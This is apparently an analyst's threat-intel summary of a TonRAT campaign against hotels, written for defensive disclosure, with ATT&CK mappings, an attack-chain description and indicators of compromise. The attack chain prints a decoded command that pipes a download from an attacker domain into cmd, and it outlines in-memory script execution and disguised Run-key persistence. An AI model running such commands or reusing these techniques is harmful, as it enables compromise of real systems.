---
id: 2026-12-tonrat-hospitality
title: Booking-themed shortcuts install TonRAT, with a payload stored on the TON blockchain
source: Palo Alto Networks Unit 42
source_url: https://github.com/PaloAltoNetworks/Unit42-timely-threat-intel/blob/main/2026-12-11-TonRAT-campaign.txt
references:
  - https://x.com/Unit42_Intel/status/2131558913472364650
reliability: B
published: 2026-12-11
observed: 2026-12-04
tlp: CLEAR
attack:
  - {id: T1566.001, name: Spearphishing Attachment}
  - {id: T1204.002, name: Malicious File}
  - {id: T1059.003, name: Windows Command Shell}
  - {id: T1027.010, name: Command Obfuscation}
  - {id: T1059.007, name: JavaScript}
  - {id: T1102.001, name: Dead Drop Resolver}
  - {id: T1547.001, name: Registry Run Keys / Startup Folder}
---

# Summary

Analyst's summary of the Unit 42 post linked above. The facts are theirs, the wording is ours.

From 2026-11-08 to 2026-12-07 hotels and similar businesses received ZIP archives that seem to
contain photos, sent from suppliers' hijacked mailboxes or as booking requests. The pictures
are shortcuts that start malware. A second campaign uses the same shortcut builder but other
servers and malware, so it probably belongs to someone else.

# Attack chain

1. The user opens a shortcut such as IMG_20261201_212247.png.lnk. It starts cmd.exe with the
   options /v and /c. With /v, a command can be put together from variables at run time, which
   hides the words curl and cmd. Decoded, it reads:
   `curl -L "customer-service-id11226[.]com" | cmd /v`
2. The downloaded commands fetch a portable copy of Node.js with curl.exe and unpack it with
   tar.exe to %LOCALAPPDATA%\Nodejs.
3. node.exe reads a script from the description of an NFT on the TON blockchain and runs it in
   memory. The script starts another hidden process with `node.exe -e`.
4. It adds a Run key value named "OneDrive " with a space at the end, which is easily mistaken
   for the real OneDrive entry.
5. TonRAT connects to polabghyu56[.]shop on port 443.

# Indicators

## File hashes (SHA-256)

- 46ff4ae57c826c7a374ab2c172c61191ff6e54a045df741cdd15f3c1fba11e4c - images_20261125_161455.zip
- dc9f38c05c4359a065af1031e6d43e767342664fdbf05fdfb173ab07e50817ec - IMG_20261125_113437.png.lnk
- 8ef2ee5e786f47c38874a2cf1b7f7f58d8272a174fc58bc3740cbb1ac1a5bf98 - images_20261202_095540.zip
- 317365600a2c3bccc010ac067d5f2cfe6a15b451d7d0dc2d5cfd131db8d35382 - IMG_20261201_212247.png.lnk
- 94a2a1a66ad2dbcb0b67ec9723b2550dadc320f870fc0848434a657c8f6a9a1d - images_20261124_170837.zip
- 42de140cdef621d5e75e433d91e28816bc464de78abf2d91bb1a3a56e5be9bfd - IMG_20261126_171752.png.lnk, second campaign
- aa714406aefdb3d7dc554d4553128125a299f70bd05b69816b9e0a342f38ca33 - opengl32sw.dll, second campaign

## Malicious domains and URLs

- customer-service-id11226[.]com - first download
- account-customer-serviceid14988[.]com - first download
- account-customer-serviceid17259[.]com - first download
- polabghyu56[.]shop - TonRAT C2
- cslichen[.]com - second campaign, download
- accounts-customersseriid17060285[.]com - second campaign, download
- account-customer-serviceid9126809[.]com - related staging domain
- account-customer-serviceid117689[.]com - related staging domain
- account-customer-serviceid182689[.]com - related staging domain
- hxxps[:]//tonapi[.]io/v2/nfts/0:6603f638f28bbdc0f2a6dbc1159f4b514eefd68df0483a62f8c84a12ed17798d - the NFT with the script
